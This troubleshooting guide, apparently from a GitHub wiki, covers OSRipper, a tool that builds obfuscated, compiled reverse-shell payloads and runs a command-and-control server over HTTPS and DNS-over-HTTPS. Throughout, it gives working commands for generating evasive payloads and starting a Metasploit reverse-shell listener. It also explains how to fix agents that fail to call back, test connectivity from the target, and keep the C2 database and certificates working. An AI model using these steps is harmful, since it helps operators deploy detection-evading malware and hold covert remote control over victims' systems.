# Troubleshooting Guide

Common issues and solutions for OSRipper usage.

## Table of Contents

- [Installation Issues](#installation-issues)
- [Payload Generation Issues](#payload-generation-issues)
- [C2 Server Issues](#c2-server-issues)
- [Connection Issues](#connection-issues)
- [Compilation Issues](#compilation-issues)
- [Performance Issues](#performance-issues)

---

## Installation Issues

### Issue: "Command not found: osripper"

**Symptoms:**
- `osripper: command not found`
- `osripper-cli: command not found`

**Solutions:**

1. **Use Python module:**
   ```bash
   python3 -m osripper
   python3 -m osripper.cli
   ```

2. **Check installation:**
   ```bash
   pip3 show osripper
   ```

3. **Reinstall:**
   ```bash
   pip3 install -e .
   ```

4. **Check PATH:**
   ```bash
   echo $PATH
   which python3
   ```

### Issue: "Module not found" errors

**Symptoms:**
- `ModuleNotFoundError: No module named 'osripper'`
- Import errors

**Solutions:**

1. **Install dependencies:**
   ```bash
   pip3 install -r requirements.txt
   ```

2. **Reinstall package:**
   ```bash
   pip3 install -e . --force-reinstall
   ```

3. **Check Python version:**
   ```bash
   python3 --version  # Should be 3.6+
   ```

4. **Use virtual environment:**
   ```bash
   python3 -m venv venv
   source venv/bin/activate
   pip3 install -r requirements.txt
   pip3 install -e .
   ```

### Issue: Permission errors

**Symptoms:**
- `Permission denied` errors
- Cannot write to directories

**Solutions:**

1. **Use --user flag:**
   ```bash
   pip3 install -r requirements.txt --user
   ```

2. **Fix permissions:**
   ```bash
   chmod +x src/osripper/cli.py
   ```

3. **Use virtual environment:**
   ```bash
   python3 -m venv venv
   source venv/bin/activate
   ```

---

## Payload Generation Issues

### Issue: Payload generation fails

**Symptoms:**
- Error during payload generation
- No output file created

**Solutions:**

1. **Check file permissions:**
   ```bash
   ls -la results/
   chmod 755 results/
   ```

2. **Check disk space:**
   ```bash
   df -h
   ```

3. **Review error messages:**
   ```bash
   osripper-cli reverse -H IP -p PORT --verbose
   ```

4. **Test with simple payload:**
   ```bash
   osripper-cli reverse -H 127.0.0.1 -p 4444
   ```

### Issue: Obfuscation fails

**Symptoms:**
- Obfuscation errors
- Syntax errors in obfuscated code

**Solutions:**

1. **Test source code first:**
   ```bash
   python3 payload.py
   ```

2. **Check Python version:**
   ```bash
   python3 --version
   ```

3. **Try standard obfuscation:**
   ```bash
   osripper-cli reverse -H IP -p PORT --obfuscate
   # Instead of --enhanced
   ```

4. **Review obfuscator logs:**
   - Check console output for errors

### Issue: Invalid parameters

**Symptoms:**
- "Invalid IP address" errors
- "Port must be between 1024 and 65535"

**Solutions:**

1. **Verify IP format:**
   ```bash
   # Valid: 192.168.1.100
   # Invalid: 192.168.1
   ```

2. **Check port range:**
   ```bash
   # Valid: 1024-65535
   # Invalid: 80, 443, etc.
   ```

3. **Validate domain:**
   ```bash
   # Valid: example.com
   # Invalid: http://example.com
   ```

---

## C2 Server Issues

### Issue: Server won't start

**Symptoms:**
- "Address already in use"
- Port binding errors

**Solutions:**

1. **Check if port is in use:**
   ```bash
   netstat -tulpn | grep 5000
   lsof -i :5000
   ```

2. **Use different port:**
   ```bash
   python -m osripper.c2.server example.com --port 8080
   ```

3. **Kill existing process:**
   ```bash
   kill -9 $(lsof -t -i:5000)
   ```

4. **Check permissions:**
   ```bash
   # Ports < 1024 require root
   sudo python -m osripper.c2.server example.com --port 80
   ```

### Issue: Web UI not accessible

**Symptoms:**
- Cannot access http://localhost:5000
- Connection refused

**Solutions:**

1. **Verify server is running:**
   ```bash
   ps aux | grep osripper
   ```

2. **Check firewall:**
   ```bash
   sudo ufw status
   sudo ufw allow 5000/tcp
   ```

3. **Check host binding:**
   ```bash
   # Use 0.0.0.0 for external access
   python -m osripper.c2.server example.com --host 0.0.0.0
   ```

4. **Test locally:**
   ```bash
   curl http://localhost:5000
   ```

### Issue: HTTPS certificate errors

**Symptoms:**
- Certificate generation fails
- SSL errors

**Solutions:**

1. **Check certificate files:**
   ```bash
   ls -la c2_server.crt c2_server.key
   ```

2. **Regenerate certificate:**
   ```bash
   rm c2_server.crt c2_server.key
   python -m osripper.c2.server example.com --https
   ```

3. **Use custom certificate:**
   ```bash
   openssl req -x509 -newkey rsa:4096 \
     -keyout server.key -out server.crt -days 365 -nodes
   
   python -m osripper.c2.server example.com \
     --https --cert server.crt --key server.key
   ```

4. **Check certificate permissions:**
   ```bash
   chmod 600 server.key
   chmod 644 server.crt
   ```

### Issue: Database errors

**Symptoms:**
- Database locked errors
- Session not saving

**Solutions:**

1. **Check database permissions:**
   ```bash
   ls -la c2_sessions.db
   chmod 644 c2_sessions.db
   ```

2. **Check disk space:**
   ```bash
   df -h
   ```

3. **Use custom database location:**
   ```bash
   python -m osripper.c2.server example.com --db /tmp/sessions.db
   ```

4. **Backup and recreate:**
   ```bash
   cp c2_sessions.db c2_sessions.db.backup
   rm c2_sessions.db
   ```

---

## Connection Issues

### Issue: Payload doesn't connect

**Symptoms:**
- No connection received
- Timeout errors

**Solutions:**

1. **Check listener:**
   ```bash
   # Verify Metasploit listener is running
   msfconsole -q -x 'use multi/handler; set payload python/meterpreter/reverse_tcp_ssl; set LHOST 0.0.0.0; set LPORT 4444; exploit'
   ```

2. **Verify IP address:**
   ```bash
   # Check your IP
   hostname -I
   curl ifconfig.me
   ```

3. **Check firewall:**
   ```bash
   # Allow incoming connections
   sudo ufw allow 4444/tcp
   ```

4. **Test connectivity:**
   ```bash
   # From target, test connection
   nc -zv YOUR_IP 4444
   ```

### Issue: DoH C2 not connecting

**Symptoms:**
- Agent not appearing in dashboard
- DNS queries failing

**Solutions:**

1. **Verify DNS resolution:**
   ```bash
   nslookup example.com
   dig example.com
   ```

2. **Check DoH endpoint:**
   ```bash
   curl "https://example.com/dns-query?name=test&type=TXT"
   ```

3. **Verify domain configuration:**
   - Check DNS A record
   - Verify domain points to server IP
   - Check port forwarding

4. **Test DoH locally:**
   ```bash
   curl "http://localhost:5000/dns-query?name=test&type=TXT"
   ```

### Issue: HTTPS C2 certificate mismatch

**Symptoms:**
- Certificate validation fails
- Connection refused

**Solutions:**

1. **Verify fingerprint:**
   ```bash
   curl http://localhost:5000/api/cert-fingerprint
   ```

2. **Check payload configuration:**
   - Ensure fingerprint matches
   - Verify base URL is correct

3. **Regenerate payload:**
   - Get new fingerprint
   - Regenerate payload with correct fingerprint

---

## Compilation Issues

### Issue: Nuitka not found

**Symptoms:**
- "Nuitka not installed" errors
- Compilation fails

**Solutions:**

1. **Install Nuitka:**
   ```bash
   pip3 install nuitka
   ```

2. **Verify installation:**
   ```bash
   python3 -m nuitka --version
   ```

3. **Check system dependencies:**
   ```bash
   # Ubuntu/Debian
   sudo apt install build-essential python3-dev
   
   # macOS
   xcode-select --install
   ```

### Issue: Compilation fails

**Symptoms:**
- Compilation errors
- Binary not created

**Solutions:**

1. **Check source code:**
   ```bash
   # Test source before compilation
   python3 payload.py
   ```

2. **Review error messages:**
   - Check Nuitka output
   - Look for missing dependencies

3. **Try without obfuscation:**
   ```bash
   osripper-cli reverse -H IP -p PORT --compile
   # Without --obfuscate
   ```

4. **Check disk space:**
   ```bash
   df -h
   # Compilation requires significant space
   ```

### Issue: Binary too large

**Symptoms:**
- Binary file is very large
- Slow execution

**Solutions:**

1. **Reduce dependencies:**
   - Minimize imports
   - Remove unused code

2. **Use optimization:**
   ```bash
   # Nuitka optimization flags (future feature)
   ```

3. **Skip compilation:**
   ```bash
   # Use Python payload instead
   osripper-cli reverse -H IP -p PORT --obfuscate
   ```

---

## Performance Issues

### Issue: Slow payload generation

**Symptoms:**
- Generation takes too long
- System becomes unresponsive

**Solutions:**

1. **Skip compilation:**
   ```bash
   # Faster without compilation
   osripper-cli reverse -H IP -p PORT --obfuscate
   ```

2. **Use standard obfuscation:**
   ```bash
   # Enhanced obfuscation is slower
   osripper-cli reverse -H IP -p PORT --obfuscate
   # Instead of --enhanced
   ```

3. **Check system resources:**
   ```bash
   top
   free -h
   ```

### Issue: High memory usage

**Symptoms:**
- System running out of memory
- OOM errors

**Solutions:**

1. **Close other applications**
2. **Use swap space:**
   ```bash
   sudo swapon --show
   ```

3. **Generate payloads one at a time**

### Issue: Database performance

**Symptoms:**
- Slow web UI
- Database queries timeout

**Solutions:**

1. **Clean old data:**
   ```bash
   sqlite3 c2_sessions.db "DELETE FROM command_history WHERE timestamp < datetime('now', '-30 days');"
   ```

2. **Vacuum database:**
   ```bash
   sqlite3 c2_sessions.db "VACUUM;"
   ```

3. **Use custom database location:**
   ```bash
   python -m osripper.c2.server example.com --db /tmp/sessions.db
   ```

---

## Getting Help

### Debug Mode

Enable debug mode for more information:

```bash
# C2 server debug mode
python -m osripper.c2.server example.com --debug

# Verbose CLI output
osripper-cli reverse -H IP -p PORT --verbose
```

### Log Files

Check log files for errors:

```bash
# Server logs (stdout/stderr)
python -m osripper.c2.server example.com 2>&1 | tee server.log

# System logs
journalctl -u osripper-c2 -f
```

### Community Support

- **GitHub Issues**: [Open an issue](https://github.com/SubGlitch1/OSRipper/issues)
- **Discussions**: [GitHub Discussions](https://github.com/SubGlitch1/OSRipper/discussions)
- **Documentation**: Check wiki pages

---

*For more information, see the [Usage Guide](Usage-Guide) and [Advanced Features](Advanced-Features) pages.*

